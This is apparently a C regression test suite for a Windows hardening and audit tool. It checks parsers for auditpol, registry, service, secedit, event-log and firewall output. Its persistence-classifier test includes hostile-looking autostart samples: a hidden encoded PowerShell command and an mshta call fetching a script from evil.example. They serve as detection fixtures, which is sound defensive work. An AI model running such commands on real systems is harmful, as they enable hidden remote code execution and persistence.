/* selftest_fix20261212n_d.c — deep10 分片 D（Windows 主检查）回归组。
 *
 * 覆盖 D-01/02/03/04/05/08/09/12/13/14/16/19/20/21/22/35/36/38/
 * 40/46 中可纯函数断言的部分；fixture 一律用真实 Windows 命令
 * 输出形态（auditpol /get、reg query、sc qc/query、secedit INF、
 * wevtutil XML、netsh state），不臆造格式。scan/fix 的排队行为
 * 无 Windows 真机不可测，靠静态正确性 + 本组解析器回归。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "selftest.h"
#include "../src/engine/winutil.h"
#include "../src/vendor/windows/checks.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

int fix20261212n_d_selftest_failures(void) { return g_fail; }
int fix20261212n_d_selftest_skips(void) { return g_skip; }

/* 真实 auditpol /get /category:* 输出形态：类别行无 Setting、
 * 子类别行两空格缩进 + 多空格列对齐。D-09：Logon/Logoff 不得
 * 命中 "Account Logon"/"Logon/Logoff" 类别行；D-02：Credential
 * Validation 在表内可解析。 */
static const char AUDITPOL_SAMPLE[] =
    "System audit policy\r\n"
    "Category/Subcategory                      Setting\r\n"
    "Account Logon\r\n"
    "  Credential Validation                   Success\r\n"
    "  Kerberos Authentication Service         No Auditing\r\n"
    "Account Management\r\n"
    "  User Account Management                 Success and Failure\r\n"
    "  Security Group Management               No Auditing\r\n"
    "Detailed Tracking\r\n"
    "  Process Creation                        Success\r\n"
    "Logon/Logoff\r\n"
    "  Logon                                   No Auditing\r\n"
    "  Logoff                                  Success\r\n"
    "  Account Lockout                         Failure\r\n"
    "  Special Logon                           Success\r\n"
    "Policy Change\r\n"
    "  Security State Change                   Success\r\n";

static void test_auditpol(void)
{
    CHECK(win_auditpol_subcat_setting(AUDITPOL_SAMPLE, "Credential Validation") == 1);
    CHECK(win_auditpol_subcat_setting(AUDITPOL_SAMPLE, "Logon") == 0);
    CHECK(win_auditpol_subcat_setting(AUDITPOL_SAMPLE, "Logoff") == 1);
    CHECK(win_auditpol_subcat_setting(AUDITPOL_SAMPLE, "Special Logon") == 1);
    CHECK(win_auditpol_subcat_setting(AUDITPOL_SAMPLE, "User Account Management") == 1);
    CHECK(win_auditpol_subcat_setting(AUDITPOL_SAMPLE, "Security Group Management") == 0);
    CHECK(win_auditpol_subcat_setting(AUDITPOL_SAMPLE, "Account Lockout") == 0);
    CHECK(win_auditpol_subcat_setting(AUDITPOL_SAMPLE, "Process Creation") == 1);
    /* 类别名本身不是子类别：无 Setting 不得解析出值 */
    CHECK(win_auditpol_subcat_setting(AUDITPOL_SAMPLE, "Account Logon") == -1);
    CHECK(win_auditpol_subcat_setting(AUDITPOL_SAMPLE, "No Such Subcat") == -1);
    CHECK(win_auditpol_subcat_setting("", "Logon") == -1);
    CHECK(win_auditpol_subcat_setting(NULL, "Logon") == -1);
}

/* 真实 reg query 输出：父键全称 HKEY_LOCAL_MACHINE、子键 GUID 行、
 * 值行四空格列分隔。D-08 父键不是子键。 */
static void test_reg_key_child(void)
{
    const char *parent =
        "HKLM\\SYSTEM\\CurrentControlSet\\Services\\NetBT\\Parameters\\Interfaces";
    CHECK(win_reg_output_key_is_child(
        "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\NetBT\\Parameters\\Interfaces",
        parent) == 0);
    CHECK(win_reg_output_key_is_child(
        "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\NetBT\\Parameters\\Interfaces\\Tcpip_{11111111-2222-3333-4444-555555555555}",
        parent) == 1);
    CHECK(win_reg_output_key_is_child(
        "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Services\\NetBT\\Parameters",
        parent) == 0);
    CHECK(win_reg_output_key_is_child(
        "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion") == 1);
}

/* 真实 reg query Run 键值行：值名可含空格（D-22）、数据含空格。 */
static void test_reg_value_line(void)
{
    char name[256], type[64], data[1024];
    CHECK(win_parse_reg_value_line(
        "    OneDrive    REG_SZ    \"C:\\Users\\wyatt\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\" /background",
        name, sizeof(name), type, sizeof(type), data, sizeof(data)) == 0);
    CHECK(strcmp(name, "OneDrive") == 0);
    CHECK(strcmp(type, "REG_SZ") == 0);
    CHECK(strstr(data, "OneDrive.exe") != NULL);
    CHECK(win_parse_reg_value_line(
        "    My App Launcher    REG_EXPAND_SZ    %ProgramFiles%\\My App\\app.exe /silent",
        name, sizeof(name), type, sizeof(type), data, sizeof(data)) == 0);
    CHECK(strcmp(name, "My App Launcher") == 0);
    CHECK(strcmp(type, "REG_EXPAND_SZ") == 0);
    CHECK(strcmp(data, "%ProgramFiles%\\My App\\app.exe /silent") == 0);
    CHECK(win_parse_reg_value_line(
        "    fDenyTSConnections    REG_DWORD    0x1",
        name, sizeof(name), type, sizeof(type), data, sizeof(data)) == 0);
    CHECK(strcmp(name, "fDenyTSConnections") == 0 && strcmp(data, "0x1") == 0);
    /* 键路径行与空行不是值行 */
    CHECK(win_parse_reg_value_line(
        "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        name, sizeof(name), type, sizeof(type), data, sizeof(data)) == -1);
    CHECK(win_parse_reg_value_line("", name, sizeof(name),
                                   type, sizeof(type), data, sizeof(data)) == -1);
}

/* 真实 sc.exe qc / query 输出形态（D-14 START_TYPE、STATE、错误码）。 */
static const char SC_QC_DEMAND[] =
    "[SC] QueryServiceConfig SUCCESS\r\n"
    "\r\n"
    "SERVICE_NAME: wuauserv\r\n"
    "        TYPE               : 20  WIN32_SHARE_PROCESS\r\n"
    "        START_TYPE         : 3   DEMAND_START\r\n"
    "        ERROR_CONTROL      : 1   NORMAL\r\n"
    "        BINARY_PATH_NAME   : C:\\Windows\\system32\\svchost.exe -k netsvcs -p\r\n"
    "        DISPLAY_NAME       : Windows Update\r\n";
static const char SC_QC_DISABLED[] =
    "SERVICE_NAME: RemoteRegistry\r\n"
    "        START_TYPE         : 4   DISABLED\r\n";
static const char SC_QC_AUTO[] =
    "SERVICE_NAME: LanmanServer\r\n"
    "        START_TYPE         : 2   AUTO_START\r\n";
static const char SC_QUERY_RUNNING[] =
    "SERVICE_NAME: wuauserv\r\n"
    "        TYPE               : 20  WIN32_SHARE_PROCESS\r\n"
    "        STATE              : 4  RUNNING\r\n"
    "                                (STOPPABLE, NOT_PAUSABLE, ACCEPTS_SHUTDOWN)\r\n";
static const char SC_FAILED_1060[] =
    "[SC] OpenService FAILED 1060:\r\n"
    "\r\n"
    "The specified service does not exist as an installed service.\r\n";

static void test_sc_parse(void)
{
    CHECK(win_sc_start_type(SC_QC_DEMAND) == 3);   /* Manual ≠ Disabled */
    CHECK(win_sc_start_type(SC_QC_DISABLED) == 4);
    CHECK(win_sc_start_type(SC_QC_AUTO) == 2);
    CHECK(win_sc_start_type(SC_FAILED_1060) == -1);
    CHECK(win_sc_start_type(NULL) == -1);
    CHECK(win_sc_state(SC_QUERY_RUNNING) == 4);
    CHECK(win_sc_error_is(SC_FAILED_1060, 1060) == 1);
    CHECK(win_sc_error_is(SC_FAILED_1060, 1062) == 0);
    CHECK(win_sc_error_is("[SC] StartService FAILED 10601:", 1060) == 0);
}

/* 真实 secedit /export INF 的 [System Access] 段形态（D-01）。 */
static const char SECEDIT_INF_OFF[] =
    "[Unicode]\r\n"
    "Unicode=yes\r\n"
    "[System Access]\r\n"
    "MinimumPasswordAge = 0\r\n"
    "MaximumPasswordAge = 42\r\n"
    "MinimumPasswordLength = 0\r\n"
    "PasswordComplexity = 0\r\n"
    "PasswordHistorySize = 0\r\n"
    "LockoutBadCount = 0\r\n"
    "[Version]\r\n"
    "signature=\"$CHICAGO$\"\r\n"
    "Revision=1\r\n";

static void test_secedit(void)
{
    CHECK(win_secedit_password_complexity(SECEDIT_INF_OFF) == 0);
    CHECK(win_secedit_password_complexity("PasswordComplexity = 1\r\n") == 1);
    CHECK(win_secedit_password_complexity("[System Access]\r\nMinimumPasswordLength = 14\r\n") == -1);
    const char *fix = win_password_complexity_fix_script();
    CHECK(strstr(fix, "PasswordComplexity = 1") != NULL);
    CHECK(strstr(fix, "secedit.exe /configure") != NULL);
    CHECK(strstr(fix, "SECURITYPOLICY") != NULL);
}

/* D-21：空输出=无事件；带属性 EventID；非空垃圾仍 -1。 */
static void test_wevtutil(void)
{
    char date[80];
    CHECK(win_wevtutil_count_events("", 1102, date, sizeof(date)) == 0);
    CHECK(win_wevtutil_count_events("  \r\n", 1102, NULL, 0) == 0);
    CHECK(win_wevtutil_count_events(NULL, 1102, NULL, 0) == -1);
    CHECK(win_wevtutil_count_events("not xml at all", 1102, NULL, 0) == -1);
    const char *attr =
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Eventlog'/>"
        "<EventID Qualifiers=\"16384\">1102</EventID>"
        "<TimeCreated SystemTime=\"2026-03-04T05:06:07.000000000Z\"/>"
        "</System></Event>";
    CHECK(win_wevtutil_count_events(attr, 1102, date, sizeof(date)) == 1);
    CHECK(strcmp(date, "2026-03-04T05:06:07.000000000Z") == 0);
    CHECK(win_wevtutil_count_events(attr, 104, NULL, 0) == 0);
}

/* D-13 分类：合法 AppData 自启干净、强标记可疑、弱信号仅 WARN。 */
static void test_persistence_classify(void)
{
    CHECK(win_persistence_classify(
        "\"C:\\Users\\wyatt\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\" /background") == 0);
    CHECK(win_persistence_classify(
        "C:\\Users\\wyatt\\AppData\\Local\\Microsoft\\Teams\\Update.exe --processStart \"Teams.exe\"") == 0);
    CHECK(win_persistence_classify(
        "C:\\Users\\wyatt\\AppData\\Local\\Discord\\Update.exe --processStart Discord.exe") == 0);
    CHECK(win_persistence_classify(
        "\"C:\\Users\\wyatt\\AppData\\Roaming\\Spotify\\Spotify.exe\" --autostart") == 0);
    /* Startup 文件夹路径本身不算弱信号 */
    CHECK(win_persistence_classify(
        "C:\\Users\\wyatt\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\helper.lnk") == 0);
    /* 强标记：合法路径也不能豁免 */
    CHECK(win_persistence_classify(
        "powershell.exe -WindowStyle Hidden -EncodedCommand aQBmAA==") == 1);
    CHECK(win_persistence_classify(
        "\"C:\\Users\\Public\\update.exe\"") == 1);
    CHECK(win_persistence_classify(
        "C:\\Users\\wyatt\\AppData\\Local\\Temp\\evil.exe") == 1);
    CHECK(win_persistence_classify(
        "mshta http://evil.example/x.hta") == 1);
    /* 弱信号：未知 AppData 程序、裸解释器 */
    CHECK(win_persistence_classify(
        "C:\\Users\\wyatt\\AppData\\Roaming\\UnknownApp\\agent.exe") == 2);
    CHECK(win_persistence_classify(
        "C:\\ProgramData\\Vendor\\svc-helper.exe") == 2);
    /* 普通系统路径干净 */
    CHECK(win_persistence_classify(
        "\"C:\\Program Files\\Vendor\\app.exe\" /tray") == 0);
    CHECK(win_persistence_classify("") == 0);
    CHECK(win_persistence_classify(NULL) == 0);
}

/* D-16：其他可用管理员确认（成员表真实形态 名|Enabled|SID）。 */
static void test_admin_disable_safe(void)
{
    const char *with_other =
        "Administrator|True|S-1-5-21-100-200-300-500\r\n"
        "wyatt|True|S-1-5-21-100-200-300-1001\r\n";
    CHECK(win_admin_disable_safe(with_other, "Administrator") == 1);
    const char *only_builtin =
        "Administrator|True|S-1-5-21-100-200-300-500\r\n";
    CHECK(win_admin_disable_safe(only_builtin, "Administrator") == 0);
    const char *other_disabled =
        "Administrator|True|S-1-5-21-100-200-300-500\r\n"
        "wyatt|False|S-1-5-21-100-200-300-1001\r\n";
    CHECK(win_admin_disable_safe(other_disabled, "Administrator") == 0);
    const char *other_unknown =
        "Administrator|True|S-1-5-21-100-200-300-500\r\n"
        "DOMAIN\\admins|unknown|S-1-5-21-100-200-300-1105\r\n";
    CHECK(win_admin_disable_safe(other_unknown, "Administrator") == 0);
    /* 内置改名：RID500 行不算"其他管理员" */
    const char *renamed =
        "boss|True|S-1-5-21-100-200-300-500\r\n";
    CHECK(win_admin_disable_safe(renamed, "boss") == 0);
    /* 含空格的其他管理员名 */
    const char *spaced =
        "Administrator|True|S-1-5-21-100-200-300-500\r\n"
        "Jane Doe|True|S-1-5-21-100-200-300-1002\r\n";
    CHECK(win_admin_disable_safe(spaced, "Administrator") == 1);
    CHECK(win_admin_disable_safe(NULL, "Administrator") == 0);
    CHECK(win_admin_disable_safe("", "Administrator") == 0);
}

/* D-19/D-40 值域判定 + D-36 RID 识别 + D-35 netsh State。 */
static void test_verdicts(void)
{
    CHECK(win_lockout_threshold_verdict(5) == 1);
    CHECK(win_lockout_threshold_verdict(10) == 1);
    CHECK(win_lockout_threshold_verdict(1) == 0);
    CHECK(win_lockout_threshold_verdict(4) == 0);
    CHECK(win_lockout_threshold_verdict(0) == 0);
    CHECK(win_lockout_threshold_verdict(-3) == 0);  /* None */
    CHECK(win_lockout_threshold_verdict(11) == 0);
    CHECK(win_lockout_threshold_verdict(-1) == -1);
    CHECK(win_auoptions_verdict(4) == 1);
    CHECK(win_auoptions_verdict(3) == 1);
    CHECK(win_auoptions_verdict(2) == 0);           /* 仅通知 */
    CHECK(win_auoptions_verdict(0) == 0);
    CHECK(win_sid_is_builtin_account("S-1-5-21-100-200-300-500") == 1);
    CHECK(win_sid_is_builtin_account("S-1-5-21-100-200-300-501") == 1);
    CHECK(win_sid_is_builtin_account("S-1-5-21-100-200-300-503") == 1);
    CHECK(win_sid_is_builtin_account("S-1-5-21-100-200-300-504") == 1);
    CHECK(win_sid_is_builtin_account("S-1-5-21-100-200-300-1001") == 0);
    CHECK(win_sid_is_builtin_account("S-1-5-32-544") == 0);
    CHECK(win_sid_is_builtin_account(NULL) == 0);
    /* 真实 netsh advfirewall show domainprofile state 形态 */
    const char *netsh_on =
        "\r\nDomain Profile Settings: \r\n"
        "----------------------------------------------------------------------\r\n"
        "State                                 ON\r\n"
        "Ok.\r\n";
    const char *netsh_off =
        "Public Profile Settings: \r\n"
        "State                                 OFF\r\n";
    CHECK(win_netsh_state_on(netsh_on) == 1);
    CHECK(win_netsh_state_on(netsh_off) == 0);
    CHECK(win_netsh_state_on("garbage\r\n") == -1);
}

void run_fix20261212n_d_selftests(void)
{
    test_auditpol();
    test_reg_key_child();
    test_reg_value_line();
    test_sc_parse();
    test_secedit();
    test_wevtutil();
    test_persistence_classify();
    test_admin_disable_safe();
    test_verdicts();
    printf("selftest_fix20261212n_d: PASS %d FAIL %d SKIP %d\n",
           g_pass, g_fail, g_skip);
}
